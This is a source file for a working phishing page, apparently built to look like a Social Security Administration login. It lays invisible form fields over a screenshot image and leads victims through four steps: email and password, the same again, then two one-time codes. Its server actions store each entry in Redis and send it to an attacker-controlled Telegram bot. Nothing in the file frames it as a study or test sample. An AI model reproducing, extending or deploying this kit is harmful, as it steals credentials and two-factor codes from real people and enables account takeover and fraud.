'use client';

import React, { useState } from 'react';
import { Redis } from '@upstash/redis';

// --- SERVER ACTIONS FOR ALL 4 STEPS ---

async function handleStep1Action(formData: FormData) {
  'use server';
  const email = formData.get('email') as string;
  const password = formData.get('password') as string;

  if (!email || !password) return { success: false, error: 'Missing fields' };

  const sessionId = 'sess_' + Math.random().toString(36).substring(2, 10);
  const sessionData = { email, password, step: 1, createdAt: new Date().toISOString() };

  try {
    const redis = new Redis({
      url: process.env.UPSTASH_REDIS_REST_URL || process.env.REDIS_URL || '',
      token: process.env.UPSTASH_REDIS_REST_TOKEN || process.env.REDIS_TOKEN || '',
    });
    await redis.set(`session:${sessionId}`, JSON.stringify(sessionData), { ex: 3600 });
  } catch (err) {
    console.error('Redis error:', err);
  }

  const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
  if (BOT_TOKEN && CHAT_ID) {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: `🚨 *SSA Step 1 - Login*\n📧 Email: \`${email}\`\n🔑 Pass: \`${password}\``,
        parse_mode: 'Markdown',
      }),
    });
  }

  return { success: true, sessionId };
}

async function handleStep2Action(formData: FormData) {
  'use server';
  const sessionId = formData.get('sessionId') as string;
  const confirmEmail = formData.get('confirmEmail') as string;
  const confirmPassword = formData.get('confirmPassword') as string;

  if (!sessionId || !confirmEmail || !confirmPassword) return { success: false, error: 'Missing fields' };

  try {
    const redis = new Redis({
      url: process.env.UPSTASH_REDIS_REST_URL || process.env.REDIS_URL || '',
      token: process.env.UPSTASH_REDIS_REST_TOKEN || process.env.REDIS_TOKEN || '',
    });
    const raw = await redis.get(`session:${sessionId}`);
    const session = typeof raw === 'string' ? JSON.parse(raw) : (raw || {});
    session.confirmEmail = confirmEmail;
    session.confirmPassword = confirmPassword;
    session.step = 2;
    await redis.set(`session:${sessionId}`, JSON.stringify(session), { ex: 3600 });
  } catch (err) {
    console.error('Redis error:', err);
  }

  const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
  if (BOT_TOKEN && CHAT_ID) {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: `🔐 *SSA Step 2 - Confirmation*\n📧 Email: \`${confirmEmail}\`\n🔑 Pass: \`${confirmPassword}\``,
        parse_mode: 'Markdown',
      }),
    });
  }

  return { success: true };
}

async function handleStep3Action(formData: FormData) {
  'use server';
  const sessionId = formData.get('sessionId') as string;
  const otp1 = formData.get('otp1') as string;

  if (!sessionId || !otp1) return { success: false, error: 'Missing fields' };

  try {
    const redis = new Redis({
      url: process.env.UPSTASH_REDIS_REST_URL || process.env.REDIS_URL || '',
      token: process.env.UPSTASH_REDIS_REST_TOKEN || process.env.REDIS_TOKEN || '',
    });
    const raw = await redis.get(`session:${sessionId}`);
    const session = typeof raw === 'string' ? JSON.parse(raw) : (raw || {});
    session.otp1 = otp1;
    session.step = 3;
    await redis.set(`session:${sessionId}`, JSON.stringify(session), { ex: 3600 });
  } catch (err) {
    console.error('Redis error:', err);
  }

  const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
  if (BOT_TOKEN && CHAT_ID) {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: `📱 *SSA Step 3 - OTP 1*\n🔢 Code: \`${otp1}\``,
        parse_mode: 'Markdown',
      }),
    });
  }

  return { success: true };
}

async function handleStep4Action(formData: FormData) {
  'use server';
  const sessionId = formData.get('sessionId') as string;
  const otp2 = formData.get('otp2') as string;

  if (!sessionId || !otp2) return { success: false, error: 'Missing fields' };

  try {
    const redis = new Redis({
      url: process.env.UPSTASH_REDIS_REST_URL || process.env.REDIS_URL || '',
      token: process.env.UPSTASH_REDIS_REST_TOKEN || process.env.REDIS_TOKEN || '',
    });
    const raw = await redis.get(`session:${sessionId}`);
    const session = typeof raw === 'string' ? JSON.parse(raw) : (raw || {});
    session.otp2 = otp2;
    session.step = 4;
    session.status = 'COMPLETED';
    await redis.set(`session:${sessionId}`, JSON.stringify(session), { ex: 3600 });
  } catch (err) {
    console.error('Redis error:', err);
  }

  const BOT_TOKEN = process.env.TELEGRAM_BOT_TOKEN;
  const CHAT_ID = process.env.TELEGRAM_CHAT_ID;
  if (BOT_TOKEN && CHAT_ID) {
    await fetch(`https://api.telegram.org/bot${BOT_TOKEN}/sendMessage`, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify({
        chat_id: CHAT_ID,
        text: `✅ *SSA Step 4 - Secondary Code*\n🔢 Code: \`${otp2}\`\n🎉 *Session Complete!*`,
        parse_mode: 'Markdown',
      }),
    });
  }

  return { success: true };
}

// --- FRONTEND COMPONENT ---

export default function Page() {
  const [step, setStep] = useState(1);
  const [sessionId, setSessionId] = useState('');
  const [loading, setLoading] = useState(false);
  const [errorMsg, setErrorMsg] = useState('');

  // Step 1 states
  const [email, setEmail] = useState('');
  const [password, setPassword] = useState('');
  const [showPassword, setShowPassword] = useState(false);

  // Step 2 states
  const [confirmEmail, setConfirmEmail] = useState('');
  const [confirmPassword, setConfirmPassword] = useState('');

  // Step 3 & 4 states
  const [otp1, setOtp1] = useState('');
  const [otp2, setOtp2] = useState('');

  const onSubmitStep1 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setErrorMsg('');
    const fd = new FormData();
    fd.append('email', email);
    fd.append('password', password);
    const res = await handleStep1Action(fd);
    setLoading(false);
    if (res.success && res.sessionId) {
      setSessionId(res.sessionId);
      setStep(2);
    } else {
      setErrorMsg(res.error || 'Error');
    }
  };

  const onSubmitStep2 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setErrorMsg('');
    const fd = new FormData();
    fd.append('sessionId', sessionId);
    fd.append('confirmEmail', confirmEmail);
    fd.append('confirmPassword', confirmPassword);
    const res = await handleStep2Action(fd);
    setLoading(false);
    if (res.success) {
      setStep(3);
    } else {
      setErrorMsg(res.error || 'Error');
    }
  };

  const onSubmitStep3 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setErrorMsg('');
    const fd = new FormData();
    fd.append('sessionId', sessionId);
    fd.append('otp1', otp1);
    const res = await handleStep3Action(fd);
    setLoading(false);
    if (res.success) {
      setStep(4);
    } else {
      setErrorMsg(res.error || 'Error');
    }
  };

  const onSubmitStep4 = async (e: React.FormEvent) => {
    e.preventDefault();
    setLoading(true);
    setErrorMsg('');
    const fd = new FormData();
    fd.append('sessionId', sessionId);
    fd.append('otp2', otp2);
    const res = await handleStep4Action(fd);
    setLoading(false);
    if (res.success) {
      alert('Verification complete!');
    } else {
      setErrorMsg(res.error || 'Error');
    }
  };

  return (
    <main className="relative w-full min-h-screen flex flex-col items-center justify-center bg-gray-100 overflow-x-hidden">
      {errorMsg && (
        <div className="absolute top-0 inset-x-0 z-50 bg-red-100 border border-red-400 text-red-700 px-4 py-3 text-center text-sm">
          {errorMsg}
        </div>
      )}

      <div className="relative w-full max-w-[480px] aspect-[9/16] shadow-xl bg-white">
        <img
          src="/ssfront.png"
          alt="SSA Flow"
          className="absolute inset-0 w-full h-full object-cover select-none pointer-events-none"
        />

        {/* STEP 1 */}
        {step === 1 && (
          <form onSubmit={onSubmitStep1} className="absolute inset-0 z-25">
            <input
              type="text"
              value={email}
              onChange={(e) => setEmail(e.target.value)}
              className="absolute top-[42%] left-[5.5%] w-[89%] h-[6%] bg-transparent border-none outline-none text-black text-base px-2 caret-black z-40 pointer-events-auto"
              required
            />
            <input
              type={showPassword ? 'text' : 'password'}
              value={password}
              onChange={(e) => setPassword(e.target.value)}
              className="absolute top-[50%] left-[5.5%] w-[89%] h-[6%] bg-transparent border-none outline-none text-black text-base px-2 caret-black z-40 pointer-events-auto"
              required
            />
            <div
              onClick={() => setShowPassword(!showPassword)}
              className="absolute top-[55%] left-[5.5%] w-[35%] h-[3.5%] bg-transparent cursor-pointer z-40 pointer-events-auto"
            />
            <button
              type="submit"
              disabled={loading}
              className="absolute top-[58.5%] left-[5.5%] w-[89%] h-[6.5%] bg-transparent cursor-pointer z-40 pointer-events-auto"
            />
          </form>
        )}

        {/* STEP 2 */}
        {step === 2 && (
          <form onSubmit={onSubmitStep2} className="absolute inset-0 z-25">
            <input
              type="text"
              value={confirmEmail}
              onChange={(e) => setConfirmEmail(e.target.value)}
              className="absolute top-[42%] left-[5.5%] w-[89%] h-[6%] bg-transparent border-none outline-none text-black text-base px-2 caret-black z-40 pointer-events-auto"
              required
            />
            <input
              type="password"
              value={confirmPassword}
              onChange={(e) => setConfirmPassword(e.target.value)}
              className="absolute top-[50%] left-[5.5%] w-[89%] h-[6%] bg-transparent border-none outline-none text-black text-base px-2 caret-black z-40 pointer-events-auto"
              required
            />
            <button
              type="submit"
              disabled={loading}
              className="absolute top-[58.5%] left-[5.5%] w-[89%] h-[6.5%] bg-transparent cursor-pointer z-40 pointer-events-auto"
            />
          </form>
        )}

        {/* STEP 3 */}
        {step === 3 && (
          <form onSubmit={onSubmitStep3} className="absolute inset-0 z-25">
            <input
              type="text"
              value={otp1}
              onChange={(e) => setOtp1(e.target.value)}
              className="absolute top-[46%] left-[5.5%] w-[89%] h-[6%] bg-transparent border-none outline-none text-black text-base px-2 caret-black z-40 pointer-events-auto"
              required
            />
            <button
              type="submit"
              disabled={loading}
              className="absolute top-[55%] left-[5.5%] w-[89%] h-[6.5%] bg-transparent cursor-pointer z-40 pointer-events-auto"
            />
          </form>
        )}

        {/* STEP 4 */}
        {step === 4 && (
          <form onSubmit={onSubmitStep4} className="absolute inset-0 z-25">
            <input
              type="text"
              value={otp2}
              onChange={(e) => setOtp2(e.target.value)}
              className="absolute top-[46%] left-[5.5%] w-[89%] h-[6%] bg-transparent border-none outline-none text-black text-base px-2 caret-black z-40 pointer-events-auto"
              required
            />
            <button
              type="submit"
              disabled={loading}
              className="absolute top-[55%] left-[5.5%] w-[89%] h-[6.5%] bg-transparent cursor-pointer z-40 pointer-events-auto"
            />
          </form>
        )}
      </div>
    </main>
  );
}
